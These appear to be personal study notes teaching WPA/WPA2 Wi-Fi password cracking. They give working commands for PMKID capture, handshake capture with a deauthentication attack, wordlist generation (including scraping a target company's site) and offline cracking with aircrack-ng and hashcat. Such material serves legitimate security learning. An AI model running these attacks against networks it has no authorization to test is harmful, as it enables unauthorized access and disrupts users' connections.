# Network Hacking - Gaining Access - WPA / WPA2 Cracking

## Introduction to WPA and WPA2 Cracking

WPA2 is what most networks use today. Unlike WEP, it uses strong encryption (AES/CCMP) and there's no statistical shortcut to crack the key. The only viable attacks are:

1. **Handshake capture + wordlist/brute-force** — capture the 4-way handshake and test passwords offline
2. **PMKID attack** — newer method, doesn't require a connected client
3. **WPS PIN attack** — if WPS is enabled on the router

The most common and reliable method is the handshake + wordlist attack.

---

## Hacking WPA & WPA2 Without a Wordlist

### The PMKID attack

This is a newer method that doesn't require waiting for a client to connect. It exploits a feature in the RSN IE (Robust Security Network Information Element) that some APs include in association frames.

The PMKID is derived from: `PMKID = HMAC-SHA1-128(PMK, "PMK Name" + AP_MAC + Client_MAC)`

Since the PMK is derived from the passphrase, if I can obtain the PMKID, I can test passphrases against it offline.

Tool for this: `hcxdumptool` + `hcxtools` + `hashcat`

```bash
# Capture PMKID
sudo hcxdumptool -i wlan0mon --enable_status=1 -o capture.pcapng

# Convert to hashcat format
hcxpcapngtool -o hash.hc22000 capture.pcapng

# Crack with hashcat
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt
```

> Not all routers are vulnerable to the PMKID attack. The handshake method is more universally applicable.

---

## Capturing the Handshake

### What is the 4-way handshake?

When a client connects to a WPA2 network, it goes through a 4-message exchange with the AP to derive session keys. This handshake contains enough information to verify a passphrase offline — but it doesn't contain the passphrase itself.

To capture it, I either wait for a client to naturally connect, or I force a reconnection using a deauth attack.

### Step-by-step

```bash
# Step 1 — monitor mode
sudo airmon-ng check kill
sudo airmon-ng start wlan0

# Step 2 — target the specific network
sudo airodump-ng --bssid AA:BB:CC:DD:EE:FF \
                 --channel 6 \
                 --write handshake \
                 wlan0mon

# Step 3 — in another terminal, deauth a client to force reconnection
sudo aireplay-ng --deauth 4 \
                 -a AA:BB:CC:DD:EE:FF \
                 -c CLIENT:MA:CA:DD:RE:SS \
                 wlan0mon
```

When the handshake is captured, airodump-ng shows `WPA handshake: AA:BB:CC:DD:EE:FF` in the top-right corner.

> The handshake only appears when a client reconnects. If no clients are on the network, I have to wait or use the PMKID method instead.

---

## Creating a Wordlist

A wordlist is just a text file with one password per line. The quality of the wordlist determines whether the attack succeeds.

### Using existing wordlists

Kali comes with `rockyou.txt`, one of the largest publicly available password lists:

```bash
ls /usr/share/wordlists/
# rockyou.txt.gz is there by default

# Unzip it
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
```

### Generating a custom wordlist with `crunch`

```bash
# crunch <min-length> <max-length> <charset> -o output.txt

# All 8-character strings using digits
crunch 8 8 0123456789 -o digits.txt

# All 6-10 character strings using lowercase + digits
crunch 6 10 abcdefghijklmnopqrstuvwxyz0123456789 -o custom.txt

# Pattern-based — @ = lowercase, , = uppercase, % = digit, ^ = symbol
crunch 8 8 -t @@@@%%%% -o pattern.txt
```

> Custom wordlists for brute-force get enormous very fast. 8 characters of just digits = 10^8 = 100 million entries. Pick patterns wisely.

### `cewl` — scrape a wordlist from a website

```bash
cewl https://targetcompany.com -m 6 -w company-words.txt
```

This grabs all words from the site with a minimum length of 6. Useful when targeting a specific organization — people often use company names, products, or slogans as passwords.

---

## Cracking WPA & WPA2 Using a Wordlist Attack

### Using aircrack-ng

```bash
sudo aircrack-ng handshake-01.cap -w /usr/share/wordlists/rockyou.txt
```

Aircrack-ng tests each password by computing the PMK and comparing it to the handshake. If it finds a match, it prints `KEY FOUND!`.

Speed: aircrack-ng is CPU-based and relatively slow — a few hundred to a few thousand passwords per second depending on hardware.

### Using hashcat (much faster — uses GPU)

```bash
# Convert the .cap to hashcat format
sudo apt install hcxtools
hcxpcapngtool -o hash.hc22000 handshake-01.cap

# Crack with hashcat
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt

# With rules (mutates words — adds numbers, capitalizes, etc.)
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

Hashcat on a modern GPU can test millions of passwords per second, making it far more practical than aircrack-ng for large wordlists.

---


_@kayShahbaaz (kayn0x)_
